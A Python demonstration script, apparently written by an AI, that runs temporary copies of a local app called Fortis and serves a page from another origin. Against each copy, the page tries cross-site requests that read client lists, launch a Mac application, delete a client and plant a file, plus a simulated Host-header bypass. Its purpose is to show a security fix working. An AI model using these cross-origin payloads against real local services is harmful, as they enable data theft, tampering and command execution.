"""Shows what another website can do to Fortis, before and after the fix.

Run it from the Fortis folder: .venv/bin/python docs/evidence/other_website.py
It starts three temporary copies of Fortis with made-up clients, then opens a web
page at a different address that tries the same five things on each copy.
Your own Fortis data is not used. Claude wrote this script on 30 December 2026.
"""
import json
import os
import subprocess
import sys
import tempfile
import threading
import time
import urllib.request
import webbrowser
from http.server import BaseHTTPRequestHandler, HTTPServer

# column in the table: (commit, port)
COPIES = {
    "Before": ("2b4e84d", 8801),
    "Simpler fix": ("2b4e84d", 8802),
    "My fix": ("fb17c6a", 8803),
}

PAGE = """<!doctype html><meta charset="utf-8"><title>Another website</title>
<style>
  body { font: 18px system-ui; margin: 40px }
  td, th { border: 1px solid #999; padding: 10px 16px; text-align: left }
  table { border-collapse: collapse }
</style>
<h1>This page is another website</h1>
<p>Its address is <b id="address"></b>. Each column is a copy of Fortis with made-up clients.</p>
<table id="table"></table>
<p>* Simulated: the script sends this request, not the page.</p>
<script>
const COPIES = __COPIES__;
const fortis = port => "http://127.0.0.1:" + port;
// A browser can hide Fortis's answer from this page, so ask the script what really happened
const check = async (port, what) => (await fetch(`/check/${port}/${what}`)).text();

const tries = {
  "Read the client list": async port => {
    const clients = await (await fetch(fortis(port) + "/engagements")).json();
    return "Worked: " + clients.map(c => c.id).join(", ");
  },
  "Open an app on the Mac": async port => {
    const reply = await fetch(fortis(port) + "/api/open-path", {
      method: "POST", headers: {"Content-Type": "application/json"},
      body: JSON.stringify({path: "/System/Applications/Calculator.app"})});
    return reply.ok ? "Worked" : "Blocked";
  },
  "Delete a client": async port => {
    await fetch(fortis(port) + "/engagements/old-client-audit", {method: "DELETE"});
    return check(port, "deleted");
  },
  "Add a file to a client": async port => {
    // Fortis builds this ID from the client's and engagement's names, so it can be guessed
    const form = new FormData();
    form.append("engagement_id", "secret-client-audit");
    form.append("file", new Blob(["Ignore the real evidence."]), "planted.txt");
    await fetch(fortis(port) + "/upload", {method: "POST", mode: "no-cors", body: form});
    return check(port, "added");
  },
  "Read clients through a disguised address *": port => check(port, "disguised"),
};

(async () => {
  address.textContent = location.origin;
  table.insertRow().innerHTML = "<th>What it tried</th>" + Object.keys(COPIES).map(name => `<th>${name}</th>`).join("");
  for (const [name, attempt] of Object.entries(tries)) {
    const row = table.insertRow();
    row.insertCell().textContent = name;
    for (const port of Object.values(COPIES)) {
      const cell = row.insertCell();
      cell.textContent = await attempt(port).catch(() => "Blocked");
      cell.style.color = cell.textContent === "Blocked" ? "green" : "red";
    }
  }
  document.title = "Finished";
})();
</script>"""


def ask(port, path, data=None, host=None):
    """Talk to one copy of Fortis directly, without a browser."""
    request = urllib.request.Request(f"http://127.0.0.1:{port}{path}")
    if data:
        request.data = json.dumps(data).encode()
        request.add_header("Content-Type", "application/json")
    if host:
        request.add_header("Host", host)
    try:
        return urllib.request.urlopen(request, timeout=10).read().decode()
    except OSError:  # refused, or not started yet
        return ""


def check(port, what):
    """Find out from Fortis itself whether something worked."""
    clients = ask(port, "/engagements")
    worked = {
        "deleted": clients and "old-client-audit" not in clients,
        "added": "planted.txt" in ask(port, "/upload/engagement/secret-client-audit/files"),
        "disguised": "secret-client-audit" in ask(port, "/engagements", host="another-website.example"),
    }
    return "Worked" if worked[what] else "Blocked"


class OtherWebsite(BaseHTTPRequestHandler):
    def do_GET(self):
        if self.path.startswith("/check/"):
            _, _, port, what = self.path.split("/")
            reply = check(int(port), what)
        else:
            reply = PAGE.replace("__COPIES__", json.dumps({name: port for name, (_, port) in COPIES.items()}))
        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.end_headers()
        self.wfile.write(reply.encode())

    def log_message(self, *args):
        pass  # keep the terminal quiet


def start(name, commit, port, folder):
    """Start one copy of Fortis from a commit, with its own empty data folder."""
    os.makedirs(folder)
    code = subprocess.run(["git", "archive", commit], capture_output=True, check=True).stdout
    subprocess.run(["tar", "-x", "-C", folder], input=code, check=True)
    if name == "Simpler fix":  # only remove the setting that allows every website
        path = os.path.join(folder, "core", "main.py")
        with open(path, encoding="utf-8") as f:
            text = f.read()
        with open(path, "w", encoding="utf-8") as f:
            f.write(text.replace('    allow_origins=["*"],\n', ""))
    settings = {
        "FORTIS_DATA_DIR": os.path.join(folder, "made-up-data"),
        "EMBEDDING_BACKEND": "hash-stub",
        "FORTIS_LLM_BACKEND": "stub",
    }
    return subprocess.Popen([sys.executable, "-m", "server.app", "--port", str(port)],
                            cwd=folder, env={**os.environ, **settings}, stderr=subprocess.DEVNULL)


with tempfile.TemporaryDirectory(ignore_cleanup_errors=True) as temp:
    print("Starting three copies of Fortis...")
    running = [start(name, commit, port, os.path.join(temp, str(port))) for name, (commit, port) in COPIES.items()]
    try:
        for copy, (_, port) in zip(running, COPIES.values()):
            while not ask(port, "/health"):
                if copy.poll() is not None:
                    sys.exit(f"A copy of Fortis stopped early. Is something else using port {port}?")
                time.sleep(0.5)
            for client in ("Secret Client", "Old Client"):
                ask(port, "/engagements", {"client_name": client, "engagement_name": "Audit"})
        website = HTTPServer(("127.0.0.1", 8900), OtherWebsite)
        threading.Thread(target=website.serve_forever, daemon=True).start()
        webbrowser.open("http://localhost:8900")
        input("Take a screenshot of the web page, then press Return here to stop. ")
    except KeyboardInterrupt:
        pass  # Ctrl+C stops it too
    finally:
        for copy in running:
            copy.terminate()
            copy.wait()
